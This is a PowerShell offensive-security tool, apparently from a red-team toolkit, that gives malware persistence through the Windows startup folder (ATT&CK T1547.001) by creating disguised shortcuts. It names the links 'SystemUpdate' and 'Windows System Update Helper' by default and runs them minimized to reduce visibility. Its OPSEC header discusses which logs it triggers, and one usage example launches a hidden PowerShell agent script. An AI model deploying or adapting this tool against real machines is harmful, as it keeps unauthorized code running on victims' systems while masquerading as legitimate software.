#Requires -Version 5.1
# ATT&CK: T1547.001 - Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder
# OPSEC: Triggers 4104 (ScriptBlock logging). LNK creation in startup folder generates a
#        file-write event (Sysmon 11). Startup folder contents are visible to any user via
#        Explorer or dir. Lower EDR visibility than Run keys on many platforms but trivial
#        to audit manually.

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

param(
    [Parameter(Mandatory)][ValidateSet("add","list","remove")][string]$Mode,
    [string]$Command     = "",
    [string]$LinkName    = "SystemUpdate",
    [string]$Description = "Windows System Update Helper",
    [ValidateSet("user","all")][string]$Scope = "user",
    [switch]$Help
)

if ($Help) {
    Get-Help $MyInvocation.MyCommand.Path -Detailed
    exit 1
}

<#
.SYNOPSIS
    Startup folder .lnk persistence manager via WScript.Shell COM object. No external tools required.

.DESCRIPTION
    Three modes: drop a .lnk shortcut into the startup folder, list startup folder contents,
    remove by link name. Uses the WScript.Shell COM object to create the shortcut — the same
    mechanism Windows Explorer uses, requiring no external tools or elevated privileges for
    the per-user startup folder.

    Startup folders:
      Per-user : %APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup  (no admin)
      All users: C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp (admin required)

.PARAMETER Mode
    add | list | remove

.PARAMETER Command
    Full path to the executable or script to launch (required for 'add').
    Arguments are separated from the target automatically.

.PARAMETER LinkName
    Name for the .lnk file (without extension). Default: SystemUpdate.

.PARAMETER Description
    Shortcut description visible in file properties. Default: Windows System Update Helper.

.PARAMETER Scope
    'user' — per-user startup folder (no admin). 'all' — all-users startup (admin required).
    Default: user.

.EXAMPLE
    # Drop a shortcut for current user
    .\startup_persist.ps1 -Mode add -Command "powershell -w hidden -c C:\Windows\Temp\agent.ps1"

    # All-users startup (admin required)
    .\startup_persist.ps1 -Mode add -Command "C:\agent.exe" -Scope all -LinkName SvcHelper

    # List startup folder contents
    .\startup_persist.ps1 -Mode list

    # Remove
    .\startup_persist.ps1 -Mode remove -LinkName SystemUpdate
#>

$startupUser = [System.Environment]::GetFolderPath("Startup")
$startupAll  = "C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp"
$startupDir  = if ($Scope -eq "all") { $startupAll } else { $startupUser }

switch ($Mode) {

    "add" {
        if ($Command -eq "") {
            Write-Host "[-] -Command is required for 'add' mode." -ForegroundColor Red
            exit 1
        }

        # Split target executable from arguments
        $target = $args_ = ""
        if ($Command -match '^"([^"]+)"\s*(.*)$') {
            $target = $Matches[1]; $args_ = $Matches[2]
        } elseif ($Command -match '^(\S+)\s*(.*)$') {
            $target = $Matches[1]; $args_ = $Matches[2]
        }

        $lnkPath = Join-Path $startupDir "$LinkName.lnk"

        Write-Host "[*] Creating startup shortcut: $lnkPath" -ForegroundColor Cyan
        Write-Host "    Target : $target" -ForegroundColor White
        Write-Host "    Args   : $args_" -ForegroundColor White
        Write-Host "    Scope  : $Scope" -ForegroundColor White

        try {
            $shell    = New-Object -ComObject WScript.Shell
            $shortcut = $shell.CreateShortcut($lnkPath)
            $shortcut.TargetPath       = $target
            $shortcut.Arguments        = $args_
            $shortcut.Description      = $Description
            $shortcut.WindowStyle      = 7  # minimized — reduces visibility
            $shortcut.WorkingDirectory = Split-Path $target -Parent -ErrorAction SilentlyContinue
            $shortcut.Save()
            [System.Runtime.Interopservices.Marshal]::ReleaseComObject($shell) | Out-Null

            Write-Host "[+] Shortcut created: $lnkPath" -ForegroundColor Green
            Write-Host "    Fires at next logon$(if ($Scope -eq 'all') { ' for all users' } else { ' for current user' })" -ForegroundColor Green
        } catch {
            Write-Host "[-] Failed to create shortcut: $($_.Exception.Message)" -ForegroundColor Red
            exit 1
        }
    }

    "list" {
        Write-Host "[*] Startup folder contents:" -ForegroundColor Cyan
        foreach ($dir in @($startupUser, $startupAll)) {
            Write-Host "  [$dir]" -ForegroundColor Yellow
            if (Test-Path $dir) {
                $items = Get-ChildItem $dir -ErrorAction SilentlyContinue
                if ($items) {
                    $items | ForEach-Object {
                        if ($_.Extension -eq ".lnk") {
                            try {
                                $sh  = New-Object -ComObject WScript.Shell
                                $lnk = $sh.CreateShortcut($_.FullName)
                                Write-Host "    [+] $($_.Name)  →  $($lnk.TargetPath) $($lnk.Arguments)" -ForegroundColor Green
                                [System.Runtime.Interopservices.Marshal]::ReleaseComObject($sh) | Out-Null
                            } catch {
                                Write-Host "    [+] $($_.Name)  (could not parse)" -ForegroundColor Yellow
                            }
                        } else {
                            Write-Host "    [-] $($_.Name)" -ForegroundColor White
                        }
                    }
                } else {
                    Write-Host "    (empty)" -ForegroundColor White
                }
            } else {
                Write-Host "    (inaccessible)" -ForegroundColor White
            }
        }
    }

    "remove" {
        $lnkPath = Join-Path $startupDir "$LinkName.lnk"
        Write-Host "[*] Removing: $lnkPath" -ForegroundColor Cyan
        if (Test-Path $lnkPath) {
            Remove-Item $lnkPath -Force
            Write-Host "[+] Removed: $lnkPath" -ForegroundColor Green
        } else {
            Write-Host "[-] Not found: $lnkPath" -ForegroundColor Yellow
            exit 1
        }
    }
}
